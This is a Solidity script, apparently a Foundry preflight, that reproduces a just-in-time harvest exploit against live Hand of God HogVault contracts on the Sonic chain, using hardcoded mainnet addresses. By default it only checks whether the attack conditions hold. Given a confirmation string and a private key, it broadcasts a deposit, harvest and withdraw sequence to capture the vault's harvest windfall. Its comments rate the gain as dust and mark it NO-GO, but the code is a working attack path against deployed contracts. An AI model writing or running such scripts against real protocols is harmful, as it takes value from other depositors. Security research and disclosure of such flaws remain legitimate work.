// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}
interface IVault is IERC20 {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function balance() external view returns (uint256);
    function strategy() external view returns (address);
}
interface IStrategy {
    function harvest() external;
    function balanceOf() external view returns (uint256);
    function lastHarvestTime() external view returns (uint256);
    function harvestInterval() external view returns (uint256);
    function paused() external view returns (bool);
}

/// @notice EX-282 (NO-GO) reproduction/preflight. Dry-run by default; sends nothing unless
/// CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX282_NO_GO and PRIVATE_KEY are set in env.
/// The full JIT path is EOA-only at harvest; profitability is dust (~$0.02 gross, <$5).
contract EX282NoGoDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant VAULT = 0x95857D206f12384913B90dD88257A35901F3651D;
    address constant STRATEGY = 0xA5dFe9fB3E56845c31cd9C086a604aD86cb57e52;
    address constant HOGLP = 0x784DD93F3c42DCbF88D45E6ad6D3CC20dA169a60;
    address constant GHOG = 0x0e899dA2aD0817ed850ce68f7f489688E4D42D9D;
    address constant OS = 0xb1e25689D55734FD3ffFc939c4C3Eb52DFf8A794;
    address constant HOG = 0xB3804bF38bD170ef65b4De8536d19a8e3600C0A9;
    bytes32 constant CONFIRM = keccak256("YES_I_UNDERSTAND_EX282_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 146, "ABORT: wrong chain id (want Sonic 146)");
        require(VAULT.code.length == 8021, "ABORT: HogVault code size changed");
        require(STRATEGY.code.length == 8670, "ABORT: HogAutoCompound code size changed");
        require(HOGLP.code.length == 15564, "ABORT: HOGLP pair code size changed");
        require(GHOG.code.length == 4973, "ABORT: GHOG code size changed");
        require(OS.code.length == 2404, "ABORT: OS code size changed");
        require(HOG.code.length == 5033, "ABORT: HOG code size changed");
        require(IVault(VAULT).strategy() == STRATEGY, "ABORT: vault strategy changed");
        require(!IStrategy(STRATEGY).paused(), "ABORT: strategy paused");
        require(
            block.timestamp >= IStrategy(STRATEGY).lastHarvestTime() + IStrategy(STRATEGY).harvestInterval(),
            "ABORT: harvest interval not elapsed"
        );
        require(IERC20(GHOG).balanceOf(STRATEGY) > 0, "ABORT: no unaccounted GHOG windfall");
        require(IERC20(HOGLP).totalSupply() > 0, "ABORT: HOGLP totalSupply zero");

        _log("DRY_RUN: preflight OK. Hand of God HogVault JIT harvest windfall is live but DUST (<$0.03 gross, net ~$0.016 << $5). VERDICT NO-GO.");
        _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX282_NO_GO and PRIVATE_KEY only to reproduce the dust NO-GO sequence.");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM && pk != 0;
        if (!armed) return;

        uint256 amount = vm.envOr("DEMO_HOGLP_WEI", uint256(0));
        require(amount > 0, "ABORT: set DEMO_HOGLP_WEI > 0 (attacker must already hold that HOGLP)");
        require(IERC20(HOGLP).balanceOf(msg.sender) >= amount, "ABORT: sender HOGLP balance below DEMO_HOGLP_WEI");

        vm.startBroadcast(pk);
        IERC20(HOGLP).approve(VAULT, type(uint256).max);
        IVault(VAULT).deposit(amount);
        uint256 shares = IERC20(VAULT).balanceOf(msg.sender);
        IStrategy(STRATEGY).harvest(); // must be sent from EOA: require(!Address.isContract(msg.sender))
        IVault(VAULT).withdraw(shares);
        vm.stopBroadcast();
        _log("BROADCASTED NO-GO reproduction: deposit/harvest/withdraw dust sequence (not profitable).");
    }
}
